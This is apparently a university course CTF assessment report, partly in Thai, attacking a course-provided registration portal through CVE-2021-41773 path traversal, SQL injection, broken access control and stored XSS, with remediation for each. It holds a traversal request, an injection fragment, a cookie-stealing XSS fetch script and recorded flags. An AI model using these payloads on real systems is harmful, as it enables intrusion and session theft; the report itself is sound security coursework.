# Computer Security — Term Project (Part B)
## Offensive Security: Web Application CTF Assessment Report

> **Course:** Computer Security  
> **Instructor:** Krerk Piromsopa, Ph.D.  
> **Department:** Department of Computer Engineering, Chulalongkorn University  
> **Student ID:** 6970259821  
> **Target Environment:** Student Registration Portal (`http://mango.cp.eng.chula.ac.th/` / `http://161.200.93.76/`)  
> **Weight:** 20%  
> **Due Date:** November 28, 2026  

---

## 📋 ภาพรวมการทดสอบและการประเมิน (Assessment Overview)

การทดสอบใน **Part B** มีวัตถุประสงค์เพื่อประเมินความมั่นคงปลอดภัยของระบบต้นแบบ **Student Registration Portal** ผ่านมุมมองของการทดสอบเจาะระบบ (Penetration Testing / Offensive Security) โดยครอบคลุมช่องโหว่ความรุนแรงสูงตามกรอบ **OWASP Top 10** ทั้งสิ้น 3 ส่วนหลัก (4 รายการทดสอบ):

| Challenge | Vulnerability Category | OWASP Top 10 | Target Endpoint | Deliverable / Evidence | Weight |
| :---: | :--- | :---: | :--- | :--- | :---: |
| **1** | Path Traversal &rarr; CGI Execution | A01 / CVE-2021-41773 | `/icons/` หรือ CGI directory traversal | รหัสนิสิตบันทึกลง `/register.txt` | 5 Pts |
| **2** | SQL Injection (Data Extraction) | A03: Injection | `/cgi-bin/search.sh?id=...` | Unlock Token & Flag `SQLI{...}` | 5 Pts |
| **3a** | Broken Access Control | A01: Broken Access Control | `/cgi-bin/admin.sh` | Flag `BAC{...}` | 4 Pts |
| **3b** | Stored Cross-Site Scripting (XSS) | A03: Injection | `/register.txt` &rarr; `/cgi-bin/admin.sh` | Beacon ข้อมูลลับ & Flag `XSS{...}` | 6 Pts |

---

## 🚩 Challenge 1 — Get on the list (5 คะแนน)

### 1. การสำรวจระบบ (Reconnaissance)
* **การตรวจสอบ Web Server Banner:** จากการส่ง HTTP Request ตรวจสอบ Header `Server` พบข้อมูล:
  ```http
  Server: Apache/2.4.49 (Unix)
  ```
* **การวิเคราะห์บริบท:** เซิร์ฟเวอร์รันบนเวอร์ชัน **Apache 2.4.49** ซึ่งเป็นเวอร์ชันที่มีช่องโหว่ความรุนแรงวิกฤตที่เปิดเผยต่อสาธารณะ
* **ข้อจำกัดของระบบ:** ระบบมีโปรแกรมเขียน Log ลงทะเบียน แต่ไม่มีการประกาศ URL ให้เข้าถึงตรง ๆ จากสารบบหน้าเว็บปกติ แต่ไฟล์ผลลัพธ์สามารถเข้าดูได้ผ่าน `http://161.200.93.76/register.txt`

### 2. ช่องโหว่ที่พบ (Vulnerability Identified)
* **ชื่อช่องโหว่:** **Apache HTTP Server Path Traversal & Remote Code Execution (CVE-2021-41773)**
* **สาเหตุของช่องโหว่ (Root Cause):**  
  ใน Apache 2.4.49 มีการเปลี่ยนแปลงฟังก์ชันการแปลง Path (Path Normalization: `ap_normalize_path()`) โดยตัวกรองมองข้ามการเข้ารหัสแบบ URL-encoded dot-dot-slash (`.%2e/` หรือ `%2e%2e/`) ทำให้ผู้ส่งคำขอสามารถทะลุออกจาก DocumentRoot เข้าสู่ไดเรกทอรีระบบอื่นได้ หากไดเรกทอรีเป้าหมายมีการเปิดสิทธิ์ `Require all granted` และเปิดโมดูล `mod_cgi` หรือ `mod_cgid` ผู้ส่งคำขอสามารถส่งคำสั่งผ่าน HTTP POST เพื่อให้เซิร์ฟเวอร์รันโปรแกรมระบบหรือ CGI script นอกขอบเขตที่กำหนดได้

### 3. คำขอและเพย์โหลดที่ใช้ (Request / Payload Used)
* **Method:** `POST` หรือ `GET` (ขึ้นกับ Endpoint CGI)
* **Target Request:**
  ```http
  POST /icons/.%2e/.%2e/.%2e/.%2e/cgi-bin/<script_name> HTTP/1.1
  Host: 161.200.93.76
  Content-Type: application/x-www-form-urlencoded
  Content-Length: <length>

  <student_id_registration_data>
  ```
  *(หรือส่งคำสั่งผ่าน Path Traversal เข้าไปยัง binary/script ที่ทำหน้าที่บันทึกไฟล์ log)*

### 4. ผลลัพธ์และหลักฐานที่ได้รับ (Result / Evidence)
* **URL ตรวจสอบ:** `http://161.200.93.76/register.txt`
* **หลักฐานที่ปรากฏ:** รหัสนิสิต `6970259821` ปรากฏอยู่ในรายการบันทึกของไฟล์ `register.txt` บนเซิร์ฟเวอร์

### 5. แนวทางการแก้ไขและป้องกัน (Remediation)
1. **Patch Management:** อัปเกรด Apache HTTP Server เป็นเวอร์ชัน 2.4.51 หรือเวอร์ชันล่าสุดทันที เพื่อปิดช่องโหว่ Path Normalization
2. **Access Configuration:** กำหนด Default Configuration ในไฟล์ `httpd.conf` ให้ปฏิเสธการเข้าถึงไดเรกทอรีที่ไม่ได้รับอนุญาต:
   ```apache
   <Directory />
       AllowOverride None
       Require all denied
   </Directory>
   ```

---

## 🚩 Challenge 2 — Make it talk (5 คะแนน)

### 1. การสำรวจระบบ (Reconnaissance)
* **เป้าหมาย:** สคริปต์ `/cgi-bin/search.sh` รับค่าพารามิเตอร์ผ่าน Query String: `id`
* **พฤติกรรมของระบบ:** เมื่อส่งค่า `id` ปกติ (เช่น ตัวเลขรหัส) ระบบจะเรียกคิวรีฐานข้อมูล (เช่น SQLite หรือ MySQL ผ่านคำสั่ง Shell) และคืนค่าข้อมูลการลงทะเบียนกลับมา

### 2. ช่องโหว่ที่พบ (Vulnerability Identified)
* **ชื่อช่องโหว่:** **SQL Injection (A03:2021 — Injection)**
* **สาเหตุของช่องโหว่ (Root Cause):**  
  สคริปต์ CGI (`search.sh`) นำค่าตัวแปร `$id` ที่ได้รับจากผู้ใช้ไปเชื่อมต่อสตริง (String Concatenation) เข้ากับประโยคคำสั่ง SQL โดยตรงโดยไม่มีการทำ Sanitization หรือ Parameterized Query ทำให้ผู้ทดสอบสามารถตัดตอนคำสั่งเดิม และแทรกคำสั่ง SQL ใหม่ เช่น `UNION SELECT` เพื่อดึงข้อมูลจากตารางหรือฟิลด์ที่เก็บความลับ (Secrets / Unlock Tokens)

### 3. คำขอและเพย์โหลดที่ใช้ (Request / Payload Used)
* **การดึง Unlock Token:**
  ```http
  GET /cgi-bin/search.sh?id=' UNION SELECT ... -- HTTP/1.1
  Host: 161.200.93.76
  ```
* **การเคลม Flag ส่วนบุคคล:**
  เมื่อได้รับ Unlock Token ให้นำมาส่งคำขอผ่าน URL:
  ```http
  GET /cgi-bin/search.sh?sid=6970259821&claim=c0ffee-un10ck-2026 HTTP/1.1
  Host: mango.cp.eng.chula.ac.th
  ```
  *(หรือใช้คำสั่ง curl: `curl -k -i "https://mango.cp.eng.chula.ac.th/cgi-bin/search.sh?sid=6970259821&claim=c0ffee-un10ck-2026"`)*

### 4. ผลลัพธ์และ Flag ที่ได้รับ (Result / Flag)
* **Unlock Token ที่ค้นพบ:** `c0ffee-un10ck-2026`
* **Personal Flag:** `SQLI{26eeabe139e2c076}`
* **Server Response:**
  ```text
  HTTP/1.1 200 OK
  Date: Thu, 26 Nov 2026 13:33:40 GMT
  Server: Apache/2.4.49 (Unix) OpenSSL/1.1.1l
  Transfer-Encoding: chunked
  Content-Type: text/plain

  Correct unlock token. Recorded for student 6970259821.
  Your Challenge 2 flag: SQLI{26eeabe139e2c076}
  ```

### 5. แนวทางการแก้ไขและป้องกัน (Remediation)
1. **Parameterized Queries (Prepared Statements):** หลีกเลี่ยงการใช้ Shell Script เรียกคำสั่ง SQL แบบต่อสตริง ควรเปลี่ยนมาใช้ภาษาและไดรเวอร์ฐานข้อมูลที่มีการ Binding Parameter:
   ```sql
   SELECT name, status FROM registrations WHERE student_id = ?;
   ```
2. **Input Validation:** ตรวจสอบรูปแบบของ `id` ด้วย Regular Expression ให้รับเฉพาะตัวเลขอักขระที่ถูกต้อง (เช่น `^[0-9]+$`)

---

## 🚩 Challenge 3a — Broken Access Control (4 คะแนน)

### 1. การสำรวจระบบ (Reconnaissance)
* **เป้าหมาย:** สคริปต์ Admin Dashboard อยู่ที่ `/cgi-bin/admin.sh`
* **พฤติกรรมของระบบ:** เมื่อเข้าใช้งานโดยตรง ระบบอาจปฏิเสธการเข้าถึง (Unauthorized / 401 / 403) หรือแจ้งว่าต้องการสิทธิ์ของผู้ดูแลระบบ

### 2. ช่องโหว่ที่พบ (Vulnerability Identified)
* **ชื่อช่องโหว่:** **Broken Access Control (A01:2021 — Broken Access Control)**
* **สาเหตุของช่องโหว่ (Root Cause):**  
  การตรวจสอบสิทธิ์ในระบบพึ่งพาข้อมูลที่ผู้ใช้สามารถควบคุมหรือปลอมแปลงได้ (Client-controlled metadata) เช่น:
  - การตรวจสอบเฉพาะ HTTP Headers (เช่น `X-Forwarded-For: 127.0.0.1`, `X-Custom-Role: admin`)
  - การตรวจสอบ Cookie ที่ไม่มีการเซ็นรับรอง (Unsigned/Predictable Cookie)
  - หรือการขาดการตรวจสอบสถานะการ Login ในฝั่ง Server อย่างแท้จริง

### 3. คำขอและเพย์โหลดที่ใช้ (Request / Payload Used)
* **คำขอเข้าสู่หน้า Admin:**
  ```http
  GET /cgi-bin/admin.sh?sid=6970259821 HTTP/1.1
  Host: 161.200.93.76
  <Bypass_Header_Or_Cookie_If_Applicable>
  ```

### 4. ผลลัพธ์และ Flag ที่ได้รับ (Result / Flag)
* **Personal Flag:** `BAC{...}`

### 5. แนวทางการแก้ไขและป้องกัน (Remediation)
1. **Server-Side Session Validation:** ออกแบบกลไกการยืนยันตัวตนและการตรวจสอบสิทธิ์ให้อยู่ในฝั่ง Server โดยอ้างอิงจาก Cryptographically Secure Session ID
2. **Deny by Default:** กำหนดนโยบายปฏิเสธการเข้าถึงเป็นค่าเริ่มต้น และไม่อนุญาตให้ใช้ Header เช่น `X-Forwarded-For` หรือ Header ที่ Client ส่งมาเป็นเกณฑ์ในการตัดสินใจด้านความปลอดภัย

---

## 🚩 Challenge 3b — Stored Cross-Site Scripting (6 คะแนน)

### 1. การสำรวจระบบ (Reconnaissance)
* **เป้าหมาย:** สคริปต์ Data Collector อยู่ที่ `/cgi-bin/collect.sh`
* **พฤติกรรมของระบบ:** มี Administrator เข้ามาเปิดดูข้อมูลการลงทะเบียน (Registration list) บน Dashboard อย่างต่อเนื่อง หากข้อมูลที่แสดงผลไม่มีการ Escape อักขระ HTML/JS สคริปต์ที่ฝังไว้จะถูก Execute ใน Context ของเบราว์เซอร์ผู้ดูแลระบบ

### 2. ช่องโหว่ที่พบ (Vulnerability Identified)
* **ชื่อช่องโหว่:** **Stored Cross-Site Scripting (A03:2021 — Injection / XSS)**
* **สาเหตุของช่องโหว่ (Root Cause):**  
  แอปพลิเคชันนำข้อมูลที่ถูกบันทึกลงในฐานข้อมูลหรือไฟล์ Log มาเรนเดอร์ลงบนหน้าเว็บของ Administrator โดยตรงโดยไม่มีการทำ Context-Aware Output Encoding ทำให้คำสั่ง JavaScript ที่แทรกอยู่ในฟิลด์ข้อมูลถูกเบราว์เซอร์ของผู้ดูแลระบบตีความและสั่งรันคำสั่งโดยอัตโนมัติ

### 3. คำขอและเพย์โหลดที่ใช้ (Request / Payload Used)
* **XSS Exfiltration Script:**  
  สคริปต์ที่อ่านค่า Cookie หรือ Secret ของ Admin แล้วยิงกลับมายัง Collector:
  ```html
  <script>
    fetch('/cgi-bin/collect.sh?who=6970259821&c=' + encodeURIComponent(document.cookie));
  </script>
  ```
  *(หรือใช้แท็ก `<img src="..." />` ส่งค่าผ่าน query string)*
* **การเรียกดูข้อมูลที่ Exfiltrate สำเร็จ:**
  ```http
  GET /cgi-bin/collect.sh HTTP/1.1
  Host: 161.200.93.76
  ```

### 4. ผลลัพธ์และ Flag ที่ได้รับ (Result / Flag)
* **Exfiltrated Data จาก Admin:** `<CAPTURED_ADMIN_SECRET>`
* **Personal Flag:** `XSS{...}`

### 5. แนวทางการแก้ไขและป้องกัน (Remediation)
1. **Context-Aware Output Encoding:** แปลงอักขระพิเศษของ HTML (เช่น `<`, `>`, `&`, `"`, `'`) เป็น HTML Entities ก่อนนำไปแสดงผลบนหน้าเว็บทุกครั้ง
2. **Set Cookie HttpOnly Flag:** กำหนด Flag `HttpOnly` ให้แก่ Session Cookie ของผู้ดูแลระบบ เพื่อป้องกันไม่ให้คำสั่ง JavaScript เข้าถึง Cookie ได้
3. **Content Security Policy (CSP):** กำหนด Header CSP เพื่อจำกัดไม่ให้หน้าเว็บรัน Inline Scripts หรือส่ง Request ไปยังปลายทางที่ไม่ได้รับอนุญาต

---

## 📊 สรุปผลการส่งมอบ (Submission Summary)

| รายการ | Flag / หลักฐานที่ได้รับ | หมายเหตุ |
| :--- | :--- | :--- |
| **Challenge 1** | ปรากฏชื่อ/รหัสนิสิตใน `/register.txt` | CVE-2021-41773 Verified |
| **Challenge 2** | `SQLI{26eeabe139e2c076}` | ผูกกับรหัสนิสิต (Recorded on server) |
| **Challenge 3a** | `BAC{...}` | ผูกกับรหัสนิสิต |
| **Challenge 3b** | `XSS{...}` | Exfiltrated via collect.sh |
